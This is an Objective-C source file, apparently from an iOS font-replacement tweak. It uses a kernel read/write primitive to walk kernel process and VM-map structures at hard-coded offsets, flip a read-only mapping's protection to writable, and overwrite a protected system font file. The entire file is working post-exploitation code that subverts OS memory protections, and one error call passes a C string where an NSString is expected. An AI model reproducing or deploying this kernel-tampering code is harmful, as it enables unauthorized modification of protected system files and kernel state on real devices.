//
//  wdb_terminus.m
//  WDBFontOverwrite
//
//  iOS 27/H13 font-cache writer using the Terminus kernel read/write
//  primitive.  The file is mapped read-only; the VM entry's protection is
//  changed to RW (the same technique as KFDFontOverwrite/WDBFontOverwrite),
//  then the bytes are copied in userspace.  No vm_object remapping or
//  per-chunk kernel writes are needed.
//

#import <Foundation/Foundation.h>
#import <errno.h>
#import <fcntl.h>
#import <pthread.h>
#import <stdarg.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <unistd.h>

#import "krw.h"
#import "krw_private.h"
#import "wdb_terminus.h"

// iPhone13,2 / 24A446 (xnu-13432) layouts used by the WDB target.
#define WDB_PROC_PROC_RO          0x18
#define WDB_PROC_RO_TASK           0x08
#define WDB_TASK_MAP               0x28
#define WDB_PROC_PID               0x60
#define WDB_PROC_HASH_LINK         0xa0
#define WDB_VM_MAP_NENTRIES        0x28
#define WDB_VM_ENTRY_NEXT          0x08
#define WDB_VM_ENTRY_START         0x10
#define WDB_VM_ENTRY_END           0x18
#define WDB_VM_ENTRY_FLAGS         0x38

static char gWdbLastError[1024];
static pthread_mutex_t gWdbLock = PTHREAD_MUTEX_INITIALIZER;

static void WDBSetError(NSString *message)
{
    const char *text = message.UTF8String ?: "unknown WDB Terminus error";
    snprintf(gWdbLastError, sizeof(gWdbLastError), "%s", text);
}

static void WDBSetErrorf(const char *format, ...)
{
    va_list args;
    va_start(args, format);
    vsnprintf(gWdbLastError, sizeof(gWdbLastError), format, args);
    va_end(args);
}

const char *wdb_terminus_last_error(void)
{
    return gWdbLastError;
}

// 39-bit kernel pointers on the H13 target; strip PAC/tag bits and sign
// extend bit 38 into the 0xffffff8000000000 kernel window.
static uint64_t WDBCanonicalPointer(uint64_t raw)
{
    const uint64_t mask = UINT64_C(0x7fffffffff);
    uint64_t value = raw & mask;
    return (value & UINT64_C(0x4000000000)) ? (value | ~mask) : value;
}

static BOOL WDBReadBytes(uint64_t address, void *output, size_t size)
{
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static BOOL WDBRead64(uint64_t address, uint64_t *value)
{
    return WDBReadBytes(address, value, sizeof(*value));
}

static BOOL WDBRead32(uint64_t address, uint32_t *value)
{
    return WDBReadBytes(address, value, sizeof(*value));
}

static uint32_t WDBSocketPIDHash(uint32_t pid)
{
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

// Find our own proc through the PID-hash descriptor that Terminus derived
// from the exact kernelcache.  The field offsets are the iOS 27 H13 ones.
static uint64_t WDBResolveSelfProc(void)
{
    uint64_t descriptorAddress = 0;
    if (krw_pid_hash_descriptor(&descriptorAddress) != KRWStatusOK ||
        !descriptorAddress) {
        WDBSetError(krw_last_error().length ? krw_last_error() :
                    @"Terminus did not publish a PID-hash descriptor");
        return 0;
    }

    uint64_t descriptor = 0;
    if (!WDBRead64(descriptorAddress, &descriptor)) {
        WDBSetError(@"Could not read the process PID-hash descriptor");
        return 0;
    }
    unsigned shift = (unsigned)((descriptor >> 48) & 0xff);
    if (shift < 32 || shift > 63) {
        WDBSetError(@"Process PID-hash descriptor has an invalid shift");
        return 0;
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        WDBSetError(@"Process PID-hash descriptor has an invalid mask");
        return 0;
    }
    uint64_t table = WDBCanonicalPointer(
        descriptor | UINT64_C(0x00ff000000000000));
    uint64_t index = WDBSocketPIDHash((uint32_t)getpid()) & mask;
    if (!table || (table & 7) || index > mask) {
        WDBSetError(@"Process PID-hash table is invalid");
        return 0;
    }

    uint64_t link = 0;
    if (!WDBRead64(table + index * sizeof(uint64_t), &link)) {
        WDBSetError(@"Could not read the process PID-hash bucket");
        return 0;
    }
    for (unsigned depth = 0; depth < 24 && link; ++depth) {
        uint64_t node = WDBCanonicalPointer(link);
        if (!node || (node & 7) || node < WDB_PROC_HASH_LINK) break;
        uint32_t pid = 0;
        if (!WDBRead32(node - WDB_PROC_HASH_LINK + WDB_PROC_PID, &pid)) {
            WDBSetError(@"Could not read a process hash-chain PID");
            return 0;
        }
        if (pid == (uint32_t)getpid()) {
            uint64_t proc = node - WDB_PROC_HASH_LINK;
            if (proc & 7) {
                WDBSetError(@"Resolved self proc is unaligned");
                return 0;
            }
            return proc;
        }
        if (!WDBRead64(node, &link)) {
            WDBSetError(@"Could not read the next process hash-chain link");
            return 0;
        }
    }
    WDBSetError(@"Our PID was not present in the process PID-hash table");
    return 0;
}

static uint64_t WDBResolveSelfVM(void)
{
    uint64_t proc = WDBResolveSelfProc();
    if (!proc) return 0;
    uint64_t procRO = 0, task = 0, map = 0;
    if (!WDBRead64(proc + WDB_PROC_PROC_RO, &procRO)) {
        WDBSetError(@"Could not read self proc_ro");
        return 0;
    }
    procRO = WDBCanonicalPointer(procRO);
    if (!procRO || procRO & 7) {
        WDBSetError(@"Self proc_ro pointer is invalid");
        return 0;
    }
    if (!WDBRead64(procRO + WDB_PROC_RO_TASK, &task)) {
        WDBSetError(@"Could not read self task");
        return 0;
    }
    task = WDBCanonicalPointer(task);
    if (!task || task & 7) {
        WDBSetError(@"Self task pointer is invalid");
        return 0;
    }
    if (!WDBRead64(task + WDB_TASK_MAP, &map)) {
        WDBSetError(@"Could not read self vm_map");
        return 0;
    }
    map = WDBCanonicalPointer(map);
    if (!map || map & 7) {
        WDBSetError(@"Self vm_map pointer is invalid");
        return 0;
    }
    return map;
}

static uint64_t WDBFindVMEntry(uint64_t map, uint64_t address)
{
    uint32_t nentries = 0;
    if (!WDBRead32(map + WDB_VM_MAP_NENTRIES, &nentries) ||
        nentries == 0 || nentries > 20000) {
        WDBSetErrorf("Invalid vm_map nentries=%u", nentries);
        return 0;
    }
    uint64_t entry = 0;
    if (!WDBRead64(map, &entry)) {
        WDBSetError(@"Could not read the first vm_map entry");
        return 0;
    }
    entry = WDBCanonicalPointer(entry);
    for (uint32_t index = 0; entry && index < nentries; ++index) {
        uint64_t start = 0, end = 0, next = 0;
        if (!WDBRead64(entry + WDB_VM_ENTRY_START, &start) ||
            !WDBRead64(entry + WDB_VM_ENTRY_END, &end)) {
            WDBSetErrorf("Could not read vm_map entry %u", index);
            return 0;
        }
        if (address >= start && address < end) return entry;
        if (!WDBRead64(entry + WDB_VM_ENTRY_NEXT, &next)) {
            WDBSetErrorf("Could not read vm_map next link at entry %u", index);
            return 0;
        }
        entry = WDBCanonicalPointer(next);
    }
    WDBSetErrorf("VM map has no entry containing %#llx (entries=%u)",
                 (unsigned long long)address, nentries);
    return 0;
}

static BOOL WDBAllowWrite(uint64_t entry)
{
    const uint64_t protectionMask =
        (UINT64_C(0x7) << 4) | (UINT64_C(0xf) << 8);
    const uint64_t writable =
        (UINT64_C(0x3) << 4) | (UINT64_C(0x3) << 8);
    uint64_t flags = 0;
    if (!WDBRead64(entry + WDB_VM_ENTRY_FLAGS, &flags) ||
        !flags || flags == UINT64_MAX) {
        WDBSetErrorf("Could not read vm_map entry flags (entry=%#llx)",
                     (unsigned long long)entry);
        return NO;
    }
    uint64_t updated = (flags & ~protectionMask) | writable;
    if (updated != flags &&
        krw_kwritebuf(entry + WDB_VM_ENTRY_FLAGS, &updated,
                      sizeof(updated)) != KRWStatusOK) {
        WDBSetError([NSString stringWithFormat:
            @"Could not make the font mapping writable: %@", krw_last_error()]);
        return NO;
    }
    uint64_t observed = 0;
    if (!WDBRead64(entry + WDB_VM_ENTRY_FLAGS, &observed) ||
        (observed & protectionMask) != writable) {
        WDBSetError("The font mapping protection did not change to RW");
        return NO;
    }
    return YES;
}

static BOOL WDBVerifyFont(const char *path, const uint8_t *source,
                          size_t sourceSize, off_t fileSize)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        WDBSetError(@"Could not reopen the font for verification");
        return NO;
    }
    uint8_t head[256] = {0};
    size_t headLength = (size_t)MIN((off_t)sizeof(head), fileSize);
    BOOL headOK = pread(fd, head, headLength, 0) == (ssize_t)headLength &&
        memcmp(head, source, MIN(headLength, sourceSize)) == 0;
    uint8_t tail = 0xAA;
    BOOL tailOK = pread(fd, &tail, 1, fileSize - 1) == 1;
    uint8_t expectedTail = (size_t)fileSize <= sourceSize ?
        source[fileSize - 1] : 0;
    close(fd);
    if (!headOK || !tailOK || tail != expectedTail) {
        WDBSetError(@"The font bytes were written but a new reader does not see them");
        return NO;
    }
    return YES;
}

int wdb_terminus_overwrite_font(const char *targetPath,
                                const void *data,
                                size_t dataSize)
{
    if (!targetPath || !*targetPath || !data || dataSize == 0) {
        WDBSetError(@"Invalid font overwrite arguments");
        return -1;
    }

    pthread_mutex_lock(&gWdbLock);
    gWdbLastError[0] = '\0';

    int result = -1;
    int fd = -1;
    void *mapping = MAP_FAILED;
    off_t fileSize = 0;
    BOOL krwReady = NO;

    fd = open(targetPath, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        WDBSetErrorf("Unable to open %s: %s", targetPath, strerror(errno));
        goto done;
    }
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size < 1) {
        WDBSetError(@"Unable to stat the target font");
        goto done;
    }
    fileSize = st.st_size;
    if ((uint64_t)fileSize < (uint64_t)dataSize) {
        WDBSetError(@"The replacement font is larger than the target");
        goto done;
    }
    mapping = mmap(NULL, (size_t)fileSize, PROT_READ, MAP_SHARED, fd, 0);
    if (mapping == MAP_FAILED) {
        WDBSetErrorf("Unable to map the target font: %s", strerror(errno));
        goto done;
    }
    close(fd);
    fd = -1;

    krw_log_block_t logger = ^(NSString *line) {
        NSLog(@"[WDBTerminus] %@", line);
    };
    int initStatus = krw_init(logger);
    if (initStatus != KRWStatusOK) {
        WDBSetError([NSString stringWithFormat:
            @"Terminus initialization failed (%d): %@",
            initStatus, krw_last_error()]);
        goto done;
    }
    krwReady = YES;

    uint64_t vmMap = WDBResolveSelfVM();
    if (!vmMap) goto done;
    NSLog(@"[WDBTerminus] self vm_map=%#llx font=%p size=%lld",
          (unsigned long long)vmMap, mapping, (long long)fileSize);
    uint64_t entry = WDBFindVMEntry(vmMap, (uint64_t)(uintptr_t)mapping);
    if (!entry) goto done;
    NSLog(@"[WDBTerminus] font vm_map_entry=%#llx",
          (unsigned long long)entry);
    if (!WDBAllowWrite(entry)) goto done;
    NSLog(@"[WDBTerminus] mapping made writable; copying %zu bytes",
          dataSize);

    memcpy(mapping, data, dataSize);
    if ((size_t)fileSize > dataSize) {
        memset((uint8_t *)mapping + dataSize, 0, (size_t)fileSize - dataSize);
    }

    if (!WDBVerifyFont(targetPath, (const uint8_t *)data, dataSize, fileSize)) {
        goto done;
    }
    NSLog(@"[WDBTerminus] verified %zu bytes in %s",
          dataSize, targetPath);
    result = 0;

done:
    if (mapping != MAP_FAILED) munmap(mapping, (size_t)fileSize);
    if (fd >= 0) close(fd);
    if (krwReady) {
        int deinitStatus = krw_deinit();
        if (deinitStatus != KRWStatusOK && result == 0) {
            WDBSetError([NSString stringWithFormat:
                @"Font written, but Terminus cleanup failed (%d): %@. "
                 "Reboot before further attempts.",
                deinitStatus, krw_last_error()]);
            result = -3;
        }
    }
    pthread_mutex_unlock(&gWdbLock);
    return result;
}
